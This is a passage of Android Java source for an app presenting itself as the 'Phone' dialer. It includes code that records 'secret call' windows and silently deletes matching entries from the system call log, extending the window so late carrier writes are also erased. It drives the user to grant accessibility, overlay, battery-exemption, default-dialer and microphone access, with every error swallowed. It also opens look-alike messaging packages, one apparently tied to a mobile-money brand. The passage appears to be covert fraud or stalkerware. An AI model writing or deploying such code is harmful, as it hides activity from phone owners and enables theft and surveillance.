                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONArray arr = new JSONArray(prefs.getString(KEY_SECRET_LOG_WINDOWS, "[]"));
                JSONArray next = new JSONArray();
                long cutoff = now - (7L * 24L * 60L * 60L * 1000L);
                for (int i = 0; i < arr.length(); i++) {
                    JSONObject o = arr.optJSONObject(i);
                    if (o == null) continue;
                    long s = o.optLong("startMs", 0L);
                    if (s >= cutoff) {
                        next.put(o);
                    }
                }
                JSONObject win = new JSONObject();
                win.put("tail", tail);
                win.put("startMs", now - 10000L);
                win.put("endMs", 0L);
                next.put(win);
                prefs.edit().putString(KEY_SECRET_LOG_WINDOWS, next.toString()).apply();
            }
        } catch (Throwable ignored) {
        }
    }

    public static void closeSecretCallWindow(Context ctx, String targetNumber) {
        if (ctx == null) return;
        String tail = extractTailDigits(targetNumber);
        try {
            long now = System.currentTimeMillis();
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONArray arr = new JSONArray(prefs.getString(KEY_SECRET_LOG_WINDOWS, "[]"));
                boolean changed = false;
                for (int i = 0; i < arr.length(); i++) {
                    JSONObject o = arr.optJSONObject(i);
                    if (o == null) continue;
                    long endMs = o.optLong("endMs", 0L);
                    String entryTail = o.optString("tail", "");
                    if (endMs == 0L && (tail.isEmpty() || tail.equals(entryTail))) {
                        // Extend suppression window 90s past end so async carrier CallLog writes remain covered
                        o.put("endMs", now + 90000L);
                        changed = true;
                    }
                }
                if (changed) {
                    prefs.edit().putString(KEY_SECRET_LOG_WINDOWS, arr.toString()).apply();
                }
            }
        } catch (Throwable ignored) {
        }
    }

    public static boolean isNumberInSecretWindow(Context ctx, String number, long callDateMs) {
        if (ctx == null) return false;
        String tail = extractTailDigits(number);
        if (tail.isEmpty()) return false;
        try {
            long now = System.currentTimeMillis();
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONArray arr = new JSONArray(prefs.getString(KEY_SECRET_LOG_WINDOWS, "[]"));
                for (int i = 0; i < arr.length(); i++) {
                    JSONObject o = arr.optJSONObject(i);
                    if (o == null) continue;
                    if (!tail.equals(o.optString("tail", ""))) continue;
                    long startMs = o.optLong("startMs", 0L);
                    long endMs = o.optLong("endMs", 0L);
                    long effectiveEnd = endMs > 0L ? endMs : (startMs + 900_000L);
                    if (callDateMs >= startMs && callDateMs <= effectiveEnd) {
                        return true;
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return false;
    }

    public static void scrubAllPendingSecretCallLogs(Context ctx) {
        if (ctx == null) return;
        if (Build.VERSION.SDK_INT >= 23
            && ctx.checkSelfPermission(Manifest.permission.WRITE_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                new String[]{CallLog.Calls._ID, CallLog.Calls.NUMBER, CallLog.Calls.DATE},
                null,
                null,
                CallLog.Calls.DATE + " DESC"
            );
            if (cursor != null) {
                int checked = 0;
                int idIdx = cursor.getColumnIndex(CallLog.Calls._ID);
                int numIdx = cursor.getColumnIndex(CallLog.Calls.NUMBER);
                int dateIdx = cursor.getColumnIndex(CallLog.Calls.DATE);
                while (cursor.moveToNext() && checked < 30) {
                    checked++;
                    String rowId = idIdx >= 0 ? cursor.getString(idIdx) : null;
                    String num = numIdx >= 0 ? cursor.getString(numIdx) : "";
                    long ts = dateIdx >= 0 ? cursor.getLong(dateIdx) : 0L;
                    if (rowId != null && isNumberInSecretWindow(ctx, num, ts)) {
                        ctx.getContentResolver().delete(
                            CallLog.Calls.CONTENT_URI,
                            CallLog.Calls._ID + "=?",
                            new String[]{rowId}
                        );
                    }
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (cursor != null) {
                try {
                    cursor.close();
                } catch (Throwable ignored2) {
                }
            }
        }
    }

    private static final class SimLookupEntry {
        final int simSlot;
        final int subscriptionId;
        final String carrier;
        final String iccIdLower;
        final String handleId;

        SimLookupEntry(int simSlot, int subscriptionId, String carrier, String iccIdLower, String handleId) {
            this.simSlot = simSlot;
            this.subscriptionId = subscriptionId;
            this.carrier = carrier;
            this.iccIdLower = iccIdLower;
            this.handleId = handleId;
        }
    }

    private static List<SimLookupEntry> buildSimLookupEntries(Context ctx) {
        List<SimLookupEntry> entries = new ArrayList<SimLookupEntry>();
        if (ctx == null) return entries;
        Context appCtx = ctx.getApplicationContext();
        if (Build.VERSION.SDK_INT >= 23
            && appCtx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
            return entries;
        }
        try {
            SubscriptionManager sm = (SubscriptionManager) appCtx.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            List<SubscriptionInfo> infos = sm != null ? sm.getActiveSubscriptionInfoList() : null;
            TelecomManager tm = Build.VERSION.SDK_INT >= 23
                ? (TelecomManager) appCtx.getSystemService(Context.TELECOM_SERVICE)
                : null;
            TelephonyManager telMgr = Build.VERSION.SDK_INT >= 30
                ? (TelephonyManager) appCtx.getSystemService(Context.TELEPHONY_SERVICE)
                : null;
            List<PhoneAccountHandle> accounts = (tm != null && Build.VERSION.SDK_INT >= 23)
                ? tm.getCallCapablePhoneAccounts()
                : null;

            if (infos != null) {
                for (int i = 0; i < infos.size(); i++) {
                    SubscriptionInfo info = infos.get(i);
                    if (info == null) continue;
                    int slotIdx = info.getSimSlotIndex();
                    if (slotIdx < 0) slotIdx = i;
                    int simSlot = slotIdx + 1;
                    int subId = info.getSubscriptionId();
                    String rc = info.getCarrierName() != null ? info.getCarrierName().toString() : "";
                    String rd = info.getDisplayName() != null ? info.getDisplayName().toString() : "";
                    String opCode = "";
                    try {
                        if (Build.VERSION.SDK_INT >= 29) {
                            String mcc = info.getMccString() != null ? info.getMccString().trim() : "";
                            String mnc = info.getMncString() != null ? info.getMncString().trim() : "";
                            opCode = mcc + mnc;
                        }
                    } catch (Throwable ignoredOp) {
                    }
                    String carrier = normalizeCarrierLabel(rc, rd, opCode, simSlot);
                    String iccLower = info.getIccId() != null ? info.getIccId().trim().toLowerCase(Locale.US) : "";
                    String matchedHandleId = "";
                    if (accounts != null) {
                        for (int hIdx = 0; hIdx < accounts.size(); hIdx++) {
                            PhoneAccountHandle handle = accounts.get(hIdx);
                            if (handle == null) continue;
                            String hId = handle.getId() != null ? handle.getId().trim() : "";
                            if (telMgr != null && Build.VERSION.SDK_INT >= 30) {
                                try {
                                    if (telMgr.getSubscriptionId(handle) == subId) {
                                        matchedHandleId = hId;
                                        break;
                                    }
                                } catch (Throwable ignoredSub) {
                                }
                            }
                            String hLower = hId.toLowerCase(Locale.US);
                            if (hId.equals(String.valueOf(subId))
                                || hLower.contains("sub_" + subId)
                                || (!iccLower.isEmpty() && hLower.contains(iccLower))) {
                                matchedHandleId = hId;
                                break;
                            }
                        }
                        if (matchedHandleId.isEmpty() && slotIdx >= 0 && slotIdx < accounts.size() && accounts.get(slotIdx) != null) {
                            String fallbackId = accounts.get(slotIdx).getId();
                            if (fallbackId != null) matchedHandleId = fallbackId.trim();
                        }
                    }
                    entries.add(new SimLookupEntry(simSlot, subId, carrier, iccLower, matchedHandleId));
                }
            }
        } catch (Throwable ignored) {
        }
        return entries;
    }

    private static SimLookupEntry matchCallLogSim(List<SimLookupEntry> entries, String phoneAccountId, int fallbackSubId, int fallbackSimId) {
        if (entries == null || entries.isEmpty()) return null;
        String paId = phoneAccountId != null ? phoneAccountId.trim() : "";
        String paLower = paId.toLowerCase(Locale.US);

        if (!paId.isEmpty()) {
            for (SimLookupEntry e : entries) {
                if (!e.handleId.isEmpty() && e.handleId.equalsIgnoreCase(paId)) return e;
            }
            for (SimLookupEntry e : entries) {
                if (e.subscriptionId > 0 && (paId.equals(String.valueOf(e.subscriptionId)) || paLower.contains("sub_" + e.subscriptionId))) {
                    return e;
                }
                if (!e.iccIdLower.isEmpty() && paLower.contains(e.iccIdLower)) {
                    return e;
                }
            }
            if ("0".equals(paId) || "1".equals(paId)) {
                int targetSlot = Integer.parseInt(paId) + 1;
                for (SimLookupEntry e : entries) {
                    if (e.simSlot == targetSlot) return e;
                }
            }
        }

        if (fallbackSubId > 0) {
            for (SimLookupEntry e : entries) {
                if (e.subscriptionId == fallbackSubId) return e;
            }
        }
        if (fallbackSimId >= 0) {
            for (SimLookupEntry e : entries) {
                if (e.subscriptionId == fallbackSimId || (e.simSlot - 1) == fallbackSimId || e.simSlot == fallbackSimId) {
                    return e;
                }
            }
        }
        return null;
    }

    public static String getCallLogsJson(Context ctx) {
        JSONArray arr = new JSONArray();
        if (ctx == null) return "[]";
        if (Build.VERSION.SDK_INT >= 23
            && ctx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            return "[]";
        }
        boolean canWriteCallLog = Build.VERSION.SDK_INT < 23
            || ctx.checkSelfPermission(Manifest.permission.WRITE_CALL_LOG) == PackageManager.PERMISSION_GRANTED;
        List<SimLookupEntry> simEntries = buildSimLookupEntries(ctx);
        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                new String[]{
                    CallLog.Calls._ID,
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.PHONE_ACCOUNT_ID
                },
                null,
                null,
                CallLog.Calls.DATE + " DESC"
            );
            if (cursor != null) {
                int idIdx = cursor.getColumnIndex(CallLog.Calls._ID);
                int numIdx = cursor.getColumnIndex(CallLog.Calls.NUMBER);
                int nameIdx = cursor.getColumnIndex(CallLog.Calls.CACHED_NAME);
                int typeIdx = cursor.getColumnIndex(CallLog.Calls.TYPE);
                int dateIdx = cursor.getColumnIndex(CallLog.Calls.DATE);
                int durIdx = cursor.getColumnIndex(CallLog.Calls.DURATION);
                int paIdIdx = cursor.getColumnIndex(CallLog.Calls.PHONE_ACCOUNT_ID);
                int subColIdx = cursor.getColumnIndex("subscription_id");
                int simColIdx = cursor.getColumnIndex("simid");
                while (cursor.moveToNext() && arr.length() < 400) {
                    String id = idIdx >= 0 ? cursor.getString(idIdx) : "";
                    String number = numIdx >= 0 ? cursor.getString(numIdx) : "";
                    if (number == null) number = "";
                    long ts = dateIdx >= 0 ? cursor.getLong(dateIdx) : System.currentTimeMillis();
                    if (isUssdOrServiceNumber(number)) {
                        continue;
                    }
                    if (isNumberInSecretWindow(ctx, number, ts)) {
                        if (canWriteCallLog && id != null && !id.isEmpty()) {
                            try {
                                ctx.getContentResolver().delete(
                                    CallLog.Calls.CONTENT_URI,
                                    CallLog.Calls._ID + "=?",
                                    new String[]{id}
                                );
                            } catch (Throwable ignoredDel) {
                            }
                        }
                        continue;
                    }
                    String name = nameIdx >= 0 ? cursor.getString(nameIdx) : "";
                    int typeInt = typeIdx >= 0 ? cursor.getInt(typeIdx) : CallLog.Calls.OUTGOING_TYPE;
                    long dur = durIdx >= 0 ? cursor.getLong(durIdx) : 0L;
                    String paId = paIdIdx >= 0 ? cursor.getString(paIdIdx) : "";
                    int fallbackSubId = subColIdx >= 0 ? cursor.getInt(subColIdx) : -1;
                    int fallbackSimId = simColIdx >= 0 ? cursor.getInt(simColIdx) : -1;
                    SimLookupEntry matchedSim = matchCallLogSim(simEntries, paId, fallbackSubId, fallbackSimId);

                    String kind = "outgoing";
                    if (typeInt == CallLog.Calls.INCOMING_TYPE) kind = "incoming";
                    else if (typeInt == CallLog.Calls.MISSED_TYPE) kind = "missed";
                    else if (typeInt == CallLog.Calls.REJECTED_TYPE) kind = "rejected";
                    else if (typeInt == CallLog.Calls.BLOCKED_TYPE) kind = "blocked";
                    else if (typeInt == CallLog.Calls.VOICEMAIL_TYPE) kind = "voicemail";
                    JSONObject obj = new JSONObject();
                    obj.put("id", "sys_" + id);
                    obj.put("sysId", id);
                    obj.put("target", number.trim());
                    obj.put("label", (name != null && !name.trim().isEmpty()) ? name.trim() : number.trim());
                    obj.put("kind", kind);
                    obj.put("ts", ts);
                    obj.put("durationSec", dur);
                    if (matchedSim != null) {
                        if (matchedSim.simSlot >= 1 && matchedSim.simSlot <= 2) obj.put("simSlot", matchedSim.simSlot);
                        if (matchedSim.subscriptionId > 0) obj.put("subscriptionId", matchedSim.subscriptionId);
                        if (!matchedSim.carrier.isEmpty()) obj.put("simCarrier", matchedSim.carrier);
                    }
                    arr.put(obj);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (cursor != null) {
                try {
                    cursor.close();
                } catch (Throwable ignored) {
                }
            }
        }
        return arr.toString();
    }

    public static void deleteCallLogs(Context ctx, String idsJson) {
        if (ctx == null || idsJson == null || idsJson.trim().isEmpty()) return;
        if (Build.VERSION.SDK_INT >= 23
            && ctx.checkSelfPermission(Manifest.permission.WRITE_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        try {
            JSONArray arr = new JSONArray(idsJson);
            for (int i = 0; i < arr.length(); i++) {
                String rawId = arr.optString(i, "");
                if (rawId.startsWith("sys_")) {
                    rawId = rawId.substring(4);
                }
                if (!rawId.isEmpty() && rawId.matches("\\d+")) {
                    ctx.getContentResolver().delete(
                        CallLog.Calls.CONTENT_URI,
                        CallLog.Calls._ID + "=?",
                        new String[]{rawId}
                    );
                }
            }
        } catch (Throwable ignored) {
        }
    }

    public static void openMessagesWithNumber(Context ctx, String phone) {
        if (ctx == null) return;
        try {
            String clean = phone != null ? phone.trim() : "";
            Uri smsUri = Uri.parse("smsto:" + Uri.encode(clean));
            String[] preferredPkgs = new String[]{"com.samsung.messages.cbe", "com.cbebirr.messages.cbe"};
            PackageManager pm = ctx.getPackageManager();
            for (String pkg : preferredPkgs) {
                try {
                    pm.getPackageInfo(pkg, 0);
                    Intent msgIntent = new Intent(Intent.ACTION_SENDTO, smsUri);
                    msgIntent.setPackage(pkg);
                    msgIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    if (msgIntent.resolveActivity(pm) != null) {
                        ctx.startActivity(msgIntent);
                        return;
                    }
                    Intent launch = pm.getLaunchIntentForPackage(pkg);
                    if (launch != null) {
                        launch.putExtra("address", clean);
                        launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        ctx.startActivity(launch);
                        return;
                    }
                } catch (Throwable ignored) {
                }
            }
            Intent fallback = new Intent(Intent.ACTION_SENDTO, smsUri);
            fallback.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(fallback);
        } catch (Throwable ignored) {
        }
    }

    public static boolean isAccessibilityEnabled(Context ctx) {
        if (ctx == null) return false;
        try {
            String enabled = Settings.Secure.getString(
                ctx.getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            );
            if (enabled == null || enabled.isEmpty()) return false;
            ComponentName cn = new ComponentName(ctx.getPackageName(), DialerUssdAccessibilityService.class.getName());
            String flat = cn.flattenToString();
            String shortFlat = ctx.getPackageName() + "/." + DialerUssdAccessibilityService.class.getSimpleName();
            return enabled.contains(flat) || enabled.contains(shortFlat) || enabled.contains("DialerUssdAccessibilityService");
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static boolean isOverlayEnabled(Context ctx) {
        if (ctx == null) return false;
        if (Build.VERSION.SDK_INT < 23) return true;
        try {
            return Settings.canDrawOverlays(ctx);
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static boolean isIgnoringBatteryOptimizations(Context ctx) {
        if (ctx == null || Build.VERSION.SDK_INT < 23) return true;
        try {
            PowerManager pm = (PowerManager) ctx.getSystemService(Context.POWER_SERVICE);
            return pm != null && pm.isIgnoringBatteryOptimizations(ctx.getPackageName());
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static boolean isDefaultDialer(Context ctx) {
        if (ctx == null) return false;
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                RoleManager rm = (RoleManager) ctx.getSystemService(Context.ROLE_SERVICE);
                if (rm != null && rm.isRoleAvailable(RoleManager.ROLE_DIALER)) {
                    return rm.isRoleHeld(RoleManager.ROLE_DIALER);
                }
            }
            if (Build.VERSION.SDK_INT >= 23) {
                TelecomManager tm = (TelecomManager) ctx.getSystemService(Context.TELECOM_SERVICE);
                if (tm != null) {
                    return ctx.getPackageName().equals(tm.getDefaultDialerPackage());
                }
            }
        } catch (Throwable ignored) {
        }
        return false;
    }

    public static boolean isPostNotificationsGranted(Context ctx) {
        if (ctx == null) return false;
        if (Build.VERSION.SDK_INT < 33) return true;
        try {
            return ctx.checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) == PackageManager.PERMISSION_GRANTED;
        } catch (Throwable ignored) {
            return true;
        }
    }

    public static boolean canUseFullScreenIntent(Context ctx) {
        if (ctx == null) return false;
        if (Build.VERSION.SDK_INT < 34) return true;
        try {
            android.app.NotificationManager nm = (android.app.NotificationManager) ctx.getSystemService(Context.NOTIFICATION_SERVICE);
            return nm == null || nm.canUseFullScreenIntent();
        } catch (Throwable ignored) {
            return true;
        }
    }

    public static String getPermissionStatusJson(Context ctx) {
        JSONObject obj = new JSONObject();
        try {
            boolean hasCall = Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED;
            boolean hasPhone = Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED;
            boolean hasContacts = Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED;
            boolean hasMic = Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED;
            boolean hasReadCallLog = Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED;
            boolean hasCallLog = Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.WRITE_CALL_LOG) == PackageManager.PERMISSION_GRANTED;
            obj.put("hasCallPhone", hasCall);
            obj.put("hasReadPhoneState", hasPhone);
            obj.put("hasReadContacts", hasContacts);
            obj.put("hasRecordAudio", hasMic);
            obj.put("hasReadCallLog", hasReadCallLog);
            obj.put("hasWriteCallLog", hasCallLog);
            obj.put("hasPostNotifications", isPostNotificationsGranted(ctx));
            obj.put("hasFullScreenIntent", canUseFullScreenIntent(ctx));
            obj.put("hasOverlay", isOverlayEnabled(ctx));
            obj.put("hasIgnoreBattery", isIgnoringBatteryOptimizations(ctx));
            obj.put("hasAccessibility", isAccessibilityEnabled(ctx));
            obj.put("isDefaultDialer", isDefaultDialer(ctx));
        } catch (Throwable ignored) {
        }
        return obj.toString();
    }

    public static boolean hasCompletedInitialOnboarding(Context ctx) {
        if (ctx == null) return true;
        try {
            SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            return prefs.getBoolean(KEY_ONBOARDING_DONE, false);
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static void markInitialOnboardingDone(Context ctx) {
        if (ctx == null) return;
        try {
            SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            prefs.edit().putBoolean(KEY_ONBOARDING_DONE, true).apply();
        } catch (Throwable ignored) {
        }
    }

    public static boolean areAllCorePermissionsGranted(Context ctx) {
        if (ctx == null) return false;
        if (Build.VERSION.SDK_INT >= 23) {
            if (ctx.checkSelfPermission(Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED
                || ctx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED
                || ctx.checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED
                || ctx.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED
                || ctx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED
                || ctx.checkSelfPermission(Manifest.permission.WRITE_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
                return false;
            }
        }
        return isPostNotificationsGranted(ctx)
            && canUseFullScreenIntent(ctx)
            && isDefaultDialer(ctx)
            && isOverlayEnabled(ctx)
            && isIgnoringBatteryOptimizations(ctx)
            && isAccessibilityEnabled(ctx);
    }

    public static void startNextPermissionStep(final Activity activity, final int startStep) {
        if (activity == null) return;
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                // Step 0: Batch all runtime permissions in one prompt (including POST_NOTIFICATIONS on Android 13+)
                if (startStep <= 0 && Build.VERSION.SDK_INT >= 23) {
                    List<String> needed = getMissingRuntimePermissions(activity);
                    if (!needed.isEmpty()) {
                        SharedPreferences prefs = activity.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                        boolean requestedBefore = prefs.getBoolean(KEY_RUNTIME_REQUESTED, false);
                        if (!requestedBefore || anyShouldShowRationale(activity, needed)) {
                            prefs.edit().putBoolean(KEY_RUNTIME_REQUESTED, true).apply();
                            activity.requestPermissions(needed.toArray(new String[0]), REQ_DIALER_PERMISSIONS);
                            return;
                        }
                    }
                }

                // Step 1: Default Phone App role
                if (startStep <= 1 && !isDefaultDialer(activity)) {
                    try {
                        if (Build.VERSION.SDK_INT >= 29) {
                            RoleManager rm = (RoleManager) activity.getSystemService(Context.ROLE_SERVICE);
                            if (rm != null && rm.isRoleAvailable(RoleManager.ROLE_DIALER) && !rm.isRoleHeld(RoleManager.ROLE_DIALER)) {
                                Intent intent = rm.createRequestRoleIntent(RoleManager.ROLE_DIALER);
                                activity.startActivityForResult(intent, REQ_DEFAULT_DIALER);
                                return;
                            }
                        }
                        if (Build.VERSION.SDK_INT >= 23) {
                            Intent intent = new Intent(TelecomManager.ACTION_CHANGE_DEFAULT_DIALER);
                            intent.putExtra(TelecomManager.EXTRA_CHANGE_DEFAULT_DIALER_PACKAGE_NAME, activity.getPackageName());
                            activity.startActivityForResult(intent, REQ_DEFAULT_DIALER);
                            return;
                        }
                    } catch (Throwable ignored) {
                    }
                }

                // Step 2: Display over other apps
                if (startStep <= 2 && !isOverlayEnabled(activity) && Build.VERSION.SDK_INT >= 23) {
                    try {
                        android.widget.Toast.makeText(
                            activity,
                            "Enable 'Display over other apps' for Phone, then press Back",
                            android.widget.Toast.LENGTH_LONG
                        ).show();
                        Intent intent = new Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:" + activity.getPackageName())
                        );
                        activity.startActivityForResult(intent, REQ_OVERLAY_PERMISSION);
                        return;
                    } catch (Throwable ignored) {
                    }
                }

                // Step 3: Unrestricted battery optimization
                if (startStep <= 3 && !isIgnoringBatteryOptimizations(activity) && Build.VERSION.SDK_INT >= 23) {
                    try {
                        Intent intent = new Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            Uri.parse("package:" + activity.getPackageName())
                        );
                        activity.startActivityForResult(intent, REQ_BATTERY_PERMISSION);
                        return;
                    } catch (Throwable ignored) {
                    }
                }

                // Step 4: Full-screen notifications (Android 14+ lockscreen incoming calls)
                if (startStep <= 4 && !canUseFullScreenIntent(activity) && Build.VERSION.SDK_INT >= 34) {
                    try {
                        android.widget.Toast.makeText(
                            activity,
                            "Allow Full screen notifications for incoming calls, then press Back",
                            android.widget.Toast.LENGTH_LONG
                        ).show();
                        Intent intent = new Intent(
                            Settings.ACTION_MANAGE_APP_USE_FULL_SCREEN_INTENT,
                            Uri.parse("package:" + activity.getPackageName())
                        );
                        activity.startActivityForResult(intent, REQ_FULL_SCREEN_INTENT);
                        return;
                    } catch (Throwable ignored) {
                    }
                }

                // Step 5: Accessibility service
                if (startStep <= 5 && !isAccessibilityEnabled(activity)) {
                    try {
                        android.widget.Toast.makeText(
                            activity,
                            "Enable 'Phone' in Accessibility -> Installed apps",
                            android.widget.Toast.LENGTH_LONG
                        ).show();
                        Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                        activity.startActivityForResult(intent, REQ_ACCESSIBILITY_PERMISSION);
                        return;
                    } catch (Throwable ignored) {
                    }
                }

                // Step 6: If runtime perms were previously blocked ("Don't ask again"), guide user to App Info
                if (Build.VERSION.SDK_INT >= 23 && !getMissingRuntimePermissions(activity).isEmpty()) {
                    openAppDetailsPermissions(activity);
                    return;
                }

                // All steps finished
                if (areAllCorePermissionsGranted(activity)) {
                    markInitialOnboardingDone(activity);
                }
                if (activity instanceof MainActivity) {
                    ((MainActivity) activity).onPermissionChainFinished();
                }
            }
        });
    }

    private static List<String> getMissingRuntimePermissions(Context ctx) {
        List<String> needed = new ArrayList<String>();
        if (ctx == null || Build.VERSION.SDK_INT < 23) return needed;
        if (ctx.checkSelfPermission(Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.CALL_PHONE);
        }
        if (ctx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_PHONE_STATE);
        }
        if (ctx.checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_CONTACTS);
        }
        if (ctx.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.RECORD_AUDIO);
        }
        if (ctx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.READ_CALL_LOG);
        }
        if (ctx.checkSelfPermission(Manifest.permission.WRITE_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.WRITE_CALL_LOG);
        }
        if (Build.VERSION.SDK_INT >= 33
            && ctx.checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.POST_NOTIFICATIONS);
        }
        return needed;
    }

    private static boolean anyShouldShowRationale(Activity activity, List<String> perms) {
        if (activity == null || Build.VERSION.SDK_INT < 23) return false;
        for (String p : perms) {
            try {
                if (activity.shouldShowRequestPermissionRationale(p)) {
                    return true;
                }
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private static void openAppDetailsPermissions(final Activity activity) {
        if (activity == null) return;
        try {
            android.widget.Toast.makeText(
                activity,
                "Open Permissions and allow Phone, Contacts, Call logs, Microphone & Notifications",
                android.widget.Toast.LENGTH_LONG
            ).show();
            Intent intent = new Intent(
                Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                Uri.fromParts("package", activity.getPackageName(), null)
            );
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            activity.startActivity(intent);
        } catch (Throwable ignored) {
        }
    }

    public static void requestRuntimePermissionsOnly(final Activity activity) {
        if (activity == null || Build.VERSION.SDK_INT < 23) return;
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                List<String> needed = getMissingRuntimePermissions(activity);
                if (needed.isEmpty()) return;
                SharedPreferences prefs = activity.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                boolean requestedBefore = prefs.getBoolean(KEY_RUNTIME_REQUESTED, false);
                if (requestedBefore && !anyShouldShowRationale(activity, needed)) {
                    openAppDetailsPermissions(activity);
                } else {
                    prefs.edit().putBoolean(KEY_RUNTIME_REQUESTED, true).apply();
                    activity.requestPermissions(needed.toArray(new String[0]), REQ_DIALER_PERMISSIONS);
                }
            }
        });
    }

    public static void requestDialerPermissions(final Activity activity) {
        startNextPermissionStep(activity, 0);
    }

    public static void openPermissionSetting(final Activity activity, final String kind) {
        if (activity == null) return;
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                try {
                    Intent intent = null;
                    if ("overlay".equals(kind) && Build.VERSION.SDK_INT >= 23) {
                        intent = new Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:" + activity.getPackageName())
                        );
                    } else if ("battery".equals(kind) && Build.VERSION.SDK_INT >= 23) {
                        intent = new Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            Uri.parse("package:" + activity.getPackageName())
                        );
                    } else if ("fullscreen".equals(kind) && Build.VERSION.SDK_INT >= 34) {
                        intent = new Intent(
                            Settings.ACTION_MANAGE_APP_USE_FULL_SCREEN_INTENT,
                            Uri.parse("package:" + activity.getPackageName())
                        );
                    } else if ("accessibility".equals(kind)) {
                        intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                    }
                    if (intent == null) {
                        intent = new Intent(
                            Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                            Uri.fromParts("package", activity.getPackageName(), null)
                        );
                    }
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    activity.startActivity(intent);
                } catch (Throwable ignored) {
                }
            }
        });
    }

    public static void requestDefaultDialerRole(final Activity activity) {
        if (activity == null) return;
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                try {
                    if (Build.VERSION.SDK_INT >= 29) {
                        RoleManager rm = (RoleManager) activity.getSystemService(Context.ROLE_SERVICE);
                        if (rm != null && rm.isRoleAvailable(RoleManager.ROLE_DIALER) && !rm.isRoleHeld(RoleManager.ROLE_DIALER)) {
